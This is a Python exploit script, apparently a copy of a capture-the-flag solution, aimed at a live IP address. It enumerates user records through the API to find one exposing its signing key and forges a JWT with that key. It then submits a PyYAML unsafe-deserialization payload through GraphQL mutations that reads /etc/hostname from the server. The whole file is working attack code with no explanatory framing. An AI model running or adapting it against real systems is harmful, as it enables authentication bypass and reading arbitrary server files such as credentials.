#!/usr/bin/env python3
"""Exact replica of solve.py exploit, reading different files."""
import requests, base64, hashlib, hmac, json, secrets

TARGET = "http://54.151.159.120:8000"
s = requests.Session()

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()
def b64url_json(data: dict) -> str:
    return b64url(json.dumps(data, separators=(",", ":")).encode())
def forge_jwt(user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"user_id": user["id"], "name": user["name"], "sign_key": user["sign_key"]}
    si = f"{b64url_json(header)}.{b64url_json(payload)}"
    sig = hmac.new(user["sign_key"].encode(), si.encode(), hashlib.sha256).digest()
    return si + "." + b64url(sig)

# Register fresh user  
uname = "q" + secrets.token_hex(4)
pw = "Q" + secrets.token_hex(8)
r = s.post(f"{TARGET}/api/signup", json={"name": uname, "password": pw}, timeout=10)
r = s.post(f"{TARGET}/api/login", json={"name": uname, "password": pw}, timeout=10)
token = r.json()["token"]
headers = {"Authorization": f"Bearer {token}"}

# Get scout
for uid in range(1, 10):
    r = s.get(f"{TARGET}/api/users/{uid}", headers=headers, timeout=10)
    if not r.ok: break
    u = r.json()
    if u.get("can_edit_yaml_bio"):
        scout = u; break

forged = forge_jwt(scout)
fh = {"Authorization": f"Bearer {forged}", "Content-Type": "application/json"}

# Check current playerBio first
r = s.post(f"{TARGET}/graphql", headers=fh, json={"query": "{ playerBio { personalInfo } }"}, timeout=10)
print(f"Current playerBio: {json.dumps(r.json(), indent=2)[:300]}\n")

# Use EXACT pattern from solve.py - read /etc/hostname
yaml = 'hostname: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ["/etc/hostname"]]'
print(f"YAML payload:\n{yaml}\n")

# Submit
submit_q = 'mutation SubmitBio($payload: String!) { submitBio(payload: $payload) { id status message } }'
r = s.post(f"{TARGET}/graphql", headers=fh, json={"query": submit_q, "variables": {"payload": yaml}}, timeout=15)
print(f"Submit: {r.json()}")
sid = r.json()["data"]["submitBio"]["id"]

# Commit
r = s.post(f"{TARGET}/graphql", headers=fh, 
    json={"query": f'mutation {{ commitBio(submissionId: {sid}) {{ status message }} }}'}, timeout=15)
print(f"Commit: {r.json()}")

# Read back
r = s.post(f"{TARGET}/graphql", headers=fh, json={"query": "{ playerBio { personalInfo } }"}, timeout=10)
pi = r.json().get("data", {}).get("playerBio", {}).get("personalInfo", {})
print(f"\nplayerBio keys: {list(pi.keys())}")
for k, v in pi.items():
    print(f"  {k}: {str(v)[:200]!r}")

if "hostname" in pi:
    print(f"\n[+] HOSTNAME: {pi['hostname']}")
else:
    print("\n[-] hostname key not found!")
